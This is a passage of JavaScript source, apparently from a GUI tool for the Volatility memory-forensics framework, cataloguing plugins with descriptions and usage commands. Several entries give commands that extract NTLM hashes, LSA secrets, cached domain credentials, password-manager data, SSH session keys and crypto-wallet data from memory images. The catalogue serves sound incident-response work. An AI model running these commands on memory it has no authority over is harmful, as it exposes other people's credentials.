      { name: "dump-dir", flag: "-D", description: "Output directory for hive files", required: false, default: "." }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  // ===== ADDITIONAL FILE PLUGINS =====
  {
    name: "iehistory",
    category: "files",
    description: "Recover Internet Explorer browsing history from process memory.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 iehistory",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "mutantscan",
    category: "files",
    description: "Scan for mutex objects (mutants) in memory using pool tag scanning.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 mutantscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "symlinkscan",
    category: "files",
    description: "Scan for symbolic link objects in memory.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 symlinkscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  // ===== ADDITIONAL MEMORY PLUGINS =====
  {
    name: "pelist",
    category: "memory",
    description: "List all PE files mapped into memory across all processes.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 pelist",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "impscan",
    category: "memory",
    description: "Scan for calls to imported functions in process memory.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 impscan --pid=1234",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to scan", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "yarascan",
    category: "memory",
    description: "Scan process or kernel memory with YARA rules.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 yarascan -Y '/regex/' or -y rules.yar",
    parameters: [
      { name: "yara-file", flag: "-y", description: "Path to YARA rules file", required: false, default: null },
      { name: "yara-rules", flag: "-Y", description: "Inline YARA rule string or regex", required: false, default: null },
      { name: "pid", flag: "--pid", description: "Process ID to scan", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows", "Linux", "Mac"]
  },
  {
    name: "bioskbd",
    category: "memory",
    description: "Read keystrokes from the BIOS memory area. Can reveal typed passwords.",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 bioskbd",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  // ===== LINUX PLUGINS =====
  {
    name: "linux_pslist",
    category: "linux",
    description: "List running processes on a Linux system by walking the task_struct list.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_pslist",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_pstree",
    category: "linux",
    description: "Display Linux process list as a parent-child tree.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_pstree",
    parameters: [],
    outputType: "tree",
    os: ["Linux"]
  },
  {
    name: "linux_psaux",
    category: "linux",
    description: "Display process details including command line and environment (like ps aux).",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_psaux",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_bash",
    category: "linux",
    description: "Recover bash command history from memory for each process.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_bash",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_proc_maps",
    category: "linux",
    description: "Display the memory map of a Linux process (/proc/[pid]/maps equivalent).",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_proc_maps --pid=1234",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to map", required: false, default: null }
    ],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_netstat",
    category: "linux",
    description: "List open network connections on a Linux system.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_netstat",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_ifconfig",
    category: "linux",
    description: "Display active Linux network interfaces and their configuration.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_ifconfig",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_lsof",
    category: "linux",
    description: "List open file descriptors for each Linux process.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_lsof",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_find_file",
    category: "linux",
    description: "Find and extract files from the Linux VFS cache in memory.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_find_file -F /etc/passwd",
    parameters: [
      { name: "findregex", flag: "-F", description: "File path or regex to search for", required: false, default: null }
    ],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_malfind",
    category: "linux",
    description: "Find potentially malicious or injected memory regions in Linux processes.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_malfind",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to scan", required: false, default: null }
    ],
    outputType: "text",
    os: ["Linux"]
  },
  {
    name: "linux_mount",
    category: "linux",
    description: "Display mounted filesystems on the Linux system.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_mount",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_dmesg",
    category: "linux",
    description: "Read the kernel ring buffer (dmesg) from memory.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_dmesg",
    parameters: [],
    outputType: "text",
    os: ["Linux"]
  },
  {
    name: "linux_keyboard_notifiers",
    category: "linux",
    description: "Detect keyboard notifier callbacks — commonly used by keylogger rootkits.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_keyboard_notifiers",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_netfilter",
    category: "linux",
    description: "Display netfilter hooks registered by kernel modules (rootkit detection).",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_netfilter",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_arp",
    category: "linux",
    description: "Display the ARP table of the Linux system.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_arp",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux_route_cache",
    category: "linux",
    description: "Display the Linux routing cache.",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 linux_route_cache",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  // ===== MAC / macOS PLUGINS =====
  {
    name: "mac_pslist",
    category: "mac",
    description: "List running processes on a macOS system.",
    usage: "vol.py -f mem.dmp --profile=MacSierra_10_12_x64 mac_pslist",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac_pstree",
    category: "mac",
    description: "Display macOS processes as a parent-child tree.",
    usage: "vol.py -f mem.dmp --profile=MacSierra_10_12_x64 mac_pstree",
    parameters: [],
    outputType: "tree",
    os: ["Mac"]
  },
  {
    name: "mac_bash",
    category: "mac",
    description: "Recover bash command history from macOS process memory.",
    usage: "vol.py -f mem.dmp --profile=MacSierra_10_12_x64 mac_bash",
    parameters: [],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac_netstat",
    category: "mac",
    description: "List open network connections on macOS.",
    usage: "vol.py -f mem.dmp --profile=MacSierra_10_12_x64 mac_netstat",
    parameters: [],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac_ifconfig",
    category: "mac",
    description: "Display active network interfaces on macOS.",
    usage: "vol.py -f mem.dmp --profile=MacSierra_10_12_x64 mac_ifconfig",
    parameters: [],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac_lsof",
    category: "mac",
    description: "List open file descriptors for each macOS process.",
    usage: "vol.py -f mem.dmp --profile=MacSierra_10_12_x64 mac_lsof",
    parameters: [],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac_find_file",
    category: "mac",
    description: "Find and extract files from the macOS VFS cache.",
    usage: "vol.py -f mem.dmp --profile=MacSierra_10_12_x64 mac_find_file -F /etc/hosts",
    parameters: [
      { name: "findregex", flag: "-F", description: "File path or regex to search for", required: false, default: null }
    ],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac_dmesg",
    category: "mac",
    description: "Read the macOS kernel message buffer.",
    usage: "vol.py -f mem.dmp --profile=MacSierra_10_12_x64 mac_dmesg",
    parameters: [],
    outputType: "text",
    os: ["Mac"]
  },
  {
    name: "mac_route",
    category: "mac",
    description: "Display the routing table on macOS.",
    usage: "vol.py -f mem.dmp --profile=MacSierra_10_12_x64 mac_route",
    parameters: [],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac_ip_filters",
    category: "mac",
    description: "Check for malicious network filters registered by kernel extensions.",
    usage: "vol.py -f mem.dmp --profile=MacSierra_10_12_x64 mac_ip_filters",
    parameters: [],
    outputType: "table",
    os: ["Mac"]
  },
  // ===== WINDOWS COMMUNITY / ADVANCED PLUGINS =====
  {
    name: "evtxlogs",
    category: "windows",
    description: "Extract Windows Event Log (EVTX) entries directly from physical memory. Recovers event logs even if cleared on disk. (community plugin by Björn Stelte)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 evtxlogs",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "winobj",
    category: "windows",
    description: "Enumerate Windows kernel objects (similar to Sysinternals WinObj). Lists named objects, symbolic links, directories in the object manager namespace. (community plugin by Aviel Zohar)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 winobj",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "rammap",
    category: "windows",
    description: "Physical address mapping similar to Sysinternals RAMMap. Shows memory usage by type and marks suspicious pages. (community plugin by Aviel Zohar)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 rammap",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "check_parent_spoof",
    category: "windows",
    description: "Detect parent process ID (PPID) spoofing — a technique used by Cobalt Strike and post-exploitation toolkits to masquerade process parentage. (community plugin by Or Chechik, Inon Weber)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 check_parent_spoof",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "cobaltstrikeparser",
    category: "windows",
    description: "Scan all process memory for CobaltStrike beacon configuration blocks and extract C2 addresses, sleep timers, jitter, and other settings. (community plugin by Kevin Breen)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 cobaltstrikeparser",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "richeaders",
    category: "windows",
    description: "Extract Rich PE headers from processes to detect masquerading binaries. Rich headers contain compiler metadata and can help identify spoofed or modified executables. (community plugin by Kevin Breen)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 richeaders",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "imgmalfind",
    category: "windows",
    description: "Identify modifications (hooks, patches, shellcode injection) in memory-mapped image files such as DLLs and executables by comparing in-memory pages with on-disk image. (community plugin by Frank Block)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 imgmalfind",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to scan", required: false, default: null },
      { name: "dump-dir", flag: "-D", description: "Dump suspicious regions to directory", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "ptemalfind",
    category: "windows",
    description: "Enumerate all Page Table Entries (PTEs) for processes and identify executable injected memory pages that bypass VAD-based detection. Catches injected shellcode hidden in non-VAD regions. (community plugin by Frank Block)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 ptemalfind",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to scan", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "ptenum",
    category: "windows",
    description: "Enumerate all PTEs for every process and return detailed analysis of memory permissions, flags and suspicious page states. Used as foundation for PteMalfind. (community plugin by Frank Block)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 ptenum --pid=1234",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to enumerate", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "multiyara",
    category: "windows",
    description: "Run multiple YARA rule files against memory simultaneously in a single pass — more efficient than running yarascan separately for each ruleset. (community plugin by silva)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 multiyara -y rules1.yar -y rules2.yar",
    parameters: [
      { name: "yara-file", flag: "-y", description: "YARA rules file (can specify multiple)", required: true, default: null },
      { name: "pid", flag: "--pid", description: "Process ID to scan", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows", "Linux"]
  },
  {
    name: "passwordmanagers",
    category: "windows",
    description: "Extract credentials stored in memory by password managers such as LastPass. Ports popular Volatility 2 plugins for forensic credential recovery. (community plugin by Kevin Breen)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 passwordmanagers",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "cryptoscan",
    category: "windows",
    description: "Analyze memory for hidden cryptocurrency wallet information stored in processes. Useful for recovering crypto assets or investigating financially motivated attacks. (community plugin by MoonGyu Lee, JeongYoon Kang)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 cryptoscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "openssh_sessionkeys",
    category: "windows",
    description: "Recover OpenSSH session keys from memory to decrypt captured SSH traffic. Works on both client and server memory images. (community plugin by Jelle Vergeer)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 openssh_sessionkeys",
    parameters: [],
    outputType: "table",
    os: ["Windows", "Linux"]
  },
  {
    name: "hyperv",
    category: "windows",
    description: "Analyze live Windows Hyper-V virtual machines through memory introspection without requiring a full VM memory dump. Adds Hyper-V layer support to Volatility 3. (community plugin by Gerhart)",
    usage: "vol.py -f mem.dmp --profile=Win7SP1x64 hyperv",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "check_fops",
    category: "windows",
    description: "Detect hooking on file_operations kernel structures. Identifies kernel-level malware manipulating cached file structures to hide files from analysis — common Linux rootkit technique. (community plugin by Asaf Eitani)",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 check_fops",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "check_seqops",
    category: "windows",
    description: "Detect manipulation of seq_operations kernel structures used by network analysis tools. Hooking these is commonly used by Linux rootkits to hide network activity from netstat. (community plugin by Asaf Eitani)",
    usage: "vol.py -f mem.dmp --profile=LinuxUbuntu1604x64 check_seqops",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  // ===== VOLATILITY 3 PLUGINS =====
  {
    name: "windows.pslist",
    category: "vol3",
    description: "[Vol3] List running processes by walking the EPROCESS doubly-linked list. Volatility 3 — no profile required, auto-detects OS.",
    usage: "vol -f mem.dmp windows.pslist",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID(s) to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.psscan",
    category: "vol3",
    description: "[Vol3] Scan for EPROCESS structures using pool tag scanning. Finds hidden and terminated processes. Volatility 3.",
    usage: "vol -f mem.dmp windows.psscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.cmdline",
    category: "vol3",
    description: "[Vol3] Display command line arguments for each process. Volatility 3.",
    usage: "vol -f mem.dmp windows.cmdline",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "windows.dlllist",
    category: "vol3",
    description: "[Vol3] List loaded DLLs for each process. Volatility 3.",
    usage: "vol -f mem.dmp windows.dlllist",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.handles",
    category: "vol3",
    description: "[Vol3] List open handles for each process. Volatility 3.",
    usage: "vol -f mem.dmp windows.handles",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.getsids",
    category: "vol3",
    description: "[Vol3] Get Security Identifiers (SIDs) associated with each process. Volatility 3.",
    usage: "vol -f mem.dmp windows.getsids",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.privs",
    category: "vol3",
    description: "[Vol3] Display process privileges and their state (enabled/disabled). Volatility 3.",
    usage: "vol -f mem.dmp windows.privs",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.envars",
    category: "vol3",
    description: "[Vol3] Display environment variables for each process. Volatility 3.",
    usage: "vol -f mem.dmp windows.envars",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to filter on", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.malfind",
    category: "vol3",
    description: "[Vol3] Find potentially malicious/injected code using VAD and PE header heuristics. Volatility 3.",
    usage: "vol -f mem.dmp windows.malfind",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to scan", required: false, default: null },
      { name: "dump", flag: "--dump", description: "Dump suspicious regions to disk", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "windows.netscan",
    category: "vol3",
    description: "[Vol3] Scan for network artifacts. Lists TCP/UDP endpoints and active connections. Volatility 3.",
    usage: "vol -f mem.dmp windows.netscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.netstat",
    category: "vol3",
    description: "[Vol3] List active network connections and sockets from kernel structures. Volatility 3.",
    usage: "vol -f mem.dmp windows.netstat",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.registry.hivelist",
    category: "vol3",
    description: "[Vol3] List registry hives found in memory. Volatility 3.",
    usage: "vol -f mem.dmp windows.registry.hivelist",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.registry.printkey",
    category: "vol3",
    description: "[Vol3] Print a specific registry key and its values. Volatility 3.",
    usage: "vol -f mem.dmp windows.registry.printkey --key 'SOFTWARE\\Microsoft\\Windows'",
    parameters: [
      { name: "key", flag: "--key", description: "Registry key path to print", required: false, default: null },
      { name: "recurse", flag: "--recurse", description: "Recurse through sub-keys", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "windows.hashdump",
    category: "vol3",
    description: "[Vol3] Dump Windows NTLM password hashes from SAM and SYSTEM registry hives. Volatility 3.",
    usage: "vol -f mem.dmp windows.hashdump",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.lsadump",
    category: "vol3",
    description: "[Vol3] Dump LSA secrets including service passwords and cached credentials. Volatility 3.",
    usage: "vol -f mem.dmp windows.lsadump",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "windows.cachedump",
    category: "vol3",
    description: "[Vol3] Dump cached domain credentials (MSCache/MSCacheV2). Volatility 3.",
    usage: "vol -f mem.dmp windows.cachedump",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.filescan",
    category: "vol3",
    description: "[Vol3] Scan for FILE_OBJECT structures in memory using pool tag scanning. Volatility 3.",
    usage: "vol -f mem.dmp windows.filescan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.mftscan.MFTScan",
    category: "vol3",
    description: "[Vol3] Scan for Master File Table (MFT) entries in memory for NTFS filesystem artifacts. Volatility 3.",
    usage: "vol -f mem.dmp windows.mftscan.MFTScan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.mftscan.ADS",
    category: "vol3",
    description: "[Vol3] Find Alternate Data Streams (ADS) in MFT entries — commonly used for data hiding. Volatility 3.",
    usage: "vol -f mem.dmp windows.mftscan.ADS",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.ssdt",
    category: "vol3",
    description: "[Vol3] Display System Service Descriptor Table entries and detect hooking by rootkits. Volatility 3.",
    usage: "vol -f mem.dmp windows.ssdt",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.modules",
    category: "vol3",
    description: "[Vol3] List loaded kernel modules by traversing PsLoadedModuleList. Volatility 3.",
    usage: "vol -f mem.dmp windows.modules",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.modscan",
    category: "vol3",
    description: "[Vol3] Scan for kernel modules using pool tag scanning — finds unlinked/hidden drivers. Volatility 3.",
    usage: "vol -f mem.dmp windows.modscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.driverscan",
    category: "vol3",
    description: "[Vol3] Scan for DRIVER_OBJECT structures using pool tag scanning. Volatility 3.",
    usage: "vol -f mem.dmp windows.driverscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.devicetree",
    category: "vol3",
    description: "[Vol3] Show device tree for loaded drivers. Volatility 3.",
    usage: "vol -f mem.dmp windows.devicetree",
    parameters: [],
    outputType: "tree",
    os: ["Windows"]
  },
  {
    name: "windows.driverirp",
    category: "vol3",
    description: "[Vol3] Display IRP handler functions for drivers — detect hooked dispatch routines. Volatility 3.",
    usage: "vol -f mem.dmp windows.driverirp",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.callbacks",
    category: "vol3",
    description: "[Vol3] Print system-wide notification routines registered by kernel drivers. Volatility 3.",
    usage: "vol -f mem.dmp windows.callbacks",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.svcscan",
    category: "vol3",
    description: "[Vol3] Scan for Windows services in memory. Volatility 3.",
    usage: "vol -f mem.dmp windows.svcscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.symlinkscan",
    category: "vol3",
    description: "[Vol3] Scan for symbolic link objects in memory. Volatility 3.",
    usage: "vol -f mem.dmp windows.symlinkscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.vadinfo",
    category: "vol3",
    description: "[Vol3] Display Virtual Address Descriptor (VAD) node information for processes. Volatility 3.",
    usage: "vol -f mem.dmp windows.vadinfo",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to inspect", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.vadwalk",
    category: "vol3",
    description: "[Vol3] Walk the VAD tree for processes. Volatility 3.",
    usage: "vol -f mem.dmp windows.vadwalk",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to walk", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.vadscan",
    category: "vol3",
    description: "[Vol3] Scan for VAD structures using pool tag scanning. Volatility 3.",
    usage: "vol -f mem.dmp windows.vadscan",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.memmap",
    category: "vol3",
    description: "[Vol3] Print the memory map of a process. Volatility 3.",
    usage: "vol -f mem.dmp windows.memmap --pid 1234",
    parameters: [
      { name: "pid", flag: "--pid", description: "Process ID to map", required: true, default: null },
      { name: "dump", flag: "--dump", description: "Dump process memory to disk", required: false, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.virtmap",
    category: "vol3",
    description: "[Vol3] List virtual memory ranges of a process. Volatility 3.",
    usage: "vol -f mem.dmp windows.virtmap",
    parameters: [],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.info",
    category: "vol3",
    description: "[Vol3] Show OS and kernel details from the memory image. Equivalent of imageinfo in Vol2. Volatility 3.",
    usage: "vol -f mem.dmp windows.info",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "windows.kdbgscan",
    category: "vol3",
    description: "[Vol3] Scan for and validate potential KDBG values. Volatility 3.",
    usage: "vol -f mem.dmp windows.kdbgscan",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "windows.crashinfo",
    category: "vol3",
    description: "[Vol3] Display information from a Windows crash dump header. Volatility 3.",
    usage: "vol -f mem.dmp windows.crashinfo",
    parameters: [],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "windows.strings",
    category: "vol3",
    description: "[Vol3] Map physical memory offset of strings back to virtual memory addresses. Volatility 3.",
    usage: "vol -f mem.dmp windows.strings --strings-file strings.txt",
    parameters: [
      { name: "strings-file", flag: "--strings-file", description: "File with strings to search for (one per line)", required: true, default: null }
    ],
    outputType: "table",
    os: ["Windows"]
  },
  {
    name: "windows.yarascan",
    category: "vol3",
    description: "[Vol3] Scan process or kernel memory with YARA rules. Volatility 3.",
    usage: "vol -f mem.dmp windows.yarascan --yara-file rules.yar",
    parameters: [
      { name: "yara-file", flag: "--yara-file", description: "Path to YARA rules file", required: false, default: null },
      { name: "yara-rules", flag: "--yara-rules", description: "Inline YARA rule string", required: false, default: null },
      { name: "pid", flag: "--pid", description: "Process ID to scan", required: false, default: null }
    ],
    outputType: "text",
    os: ["Windows"]
  },
  {
    name: "linux.pslist",
    category: "vol3",
    description: "[Vol3] List running Linux processes by walking the task_struct list. Volatility 3.",
    usage: "vol -f mem.dmp linux.pslist",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux.pstree",
    category: "vol3",
    description: "[Vol3] Display Linux processes as a parent-child tree. Volatility 3.",
    usage: "vol -f mem.dmp linux.pstree",
    parameters: [],
    outputType: "tree",
    os: ["Linux"]
  },
  {
    name: "linux.bash",
    category: "vol3",
    description: "[Vol3] Recover bash command history from Linux process memory. Volatility 3.",
    usage: "vol -f mem.dmp linux.bash",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux.netstat",
    category: "vol3",
    description: "[Vol3] List open network connections on a Linux system. Volatility 3.",
    usage: "vol -f mem.dmp linux.netstat",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux.lsof",
    category: "vol3",
    description: "[Vol3] List open file descriptors for each Linux process. Volatility 3.",
    usage: "vol -f mem.dmp linux.lsof",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux.malfind",
    category: "vol3",
    description: "[Vol3] Find potentially malicious or injected memory regions in Linux processes. Volatility 3.",
    usage: "vol -f mem.dmp linux.malfind",
    parameters: [],
    outputType: "text",
    os: ["Linux"]
  },
  {
    name: "linux.mount",
    category: "vol3",
    description: "[Vol3] Display mounted filesystems on the Linux system. Volatility 3.",
    usage: "vol -f mem.dmp linux.mount",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "linux.ifconfig",
    category: "vol3",
    description: "[Vol3] Display active Linux network interfaces and configuration. Volatility 3.",
    usage: "vol -f mem.dmp linux.ifconfig",
    parameters: [],
    outputType: "table",
    os: ["Linux"]
  },
  {
    name: "mac.pslist",
    category: "vol3",
    description: "[Vol3] List running processes on a macOS system. Volatility 3.",
    usage: "vol -f mem.dmp mac.pslist",
    parameters: [],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac.pstree",
    category: "vol3",
    description: "[Vol3] Display macOS processes as a parent-child tree. Volatility 3.",
    usage: "vol -f mem.dmp mac.pstree",
    parameters: [],
    outputType: "tree",
    os: ["Mac"]
  },
  {
    name: "mac.bash",
    category: "vol3",
    description: "[Vol3] Recover bash history from macOS process memory. Volatility 3.",
    usage: "vol -f mem.dmp mac.bash",
    parameters: [],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac.netstat",
    category: "vol3",
    description: "[Vol3] List open network connections on macOS. Volatility 3.",
    usage: "vol -f mem.dmp mac.netstat",
    parameters: [],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac.ifconfig",
    category: "vol3",
    description: "[Vol3] Display active network interfaces on macOS. Volatility 3.",
    usage: "vol -f mem.dmp mac.ifconfig",
    parameters: [],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac.lsof",
    category: "vol3",
    description: "[Vol3] List open file descriptors for each macOS process. Volatility 3.",
    usage: "vol -f mem.dmp mac.lsof",
    parameters: [],
    outputType: "table",
    os: ["Mac"]
  },
  {
    name: "mac.malfind",
    category: "vol3",
    description: "[Vol3] Find potentially malicious or injected memory regions in macOS processes. Volatility 3.",
    usage: "vol -f mem.dmp mac.malfind",
    parameters: [],
    outputType: "text",
    os: ["Mac"]
  }
];
function getPluginByName(name) {
  return ALL_PLUGINS.find((p) => p.name === name);
}
let VOL2_CMD = "vol.py";
let VOL3_CMD = "vol";
let VENV_PYTHON = "";
function configureVolatilityPaths(opts) {
  const venvDir = path.join(opts.userDataPath, "venv");
  const isWin = process.platform === "win32";
  const venvPython = isWin ? path.join(venvDir, "Scripts", "python.exe") : path.join(venvDir, "bin", "python3");
  if (fs.existsSync(venvPython)) {
    VENV_PYTHON = venvPython;
    const venvVol3 = isWin ? path.join(venvDir, "Scripts", "vol.exe") : path.join(venvDir, "bin", "vol");
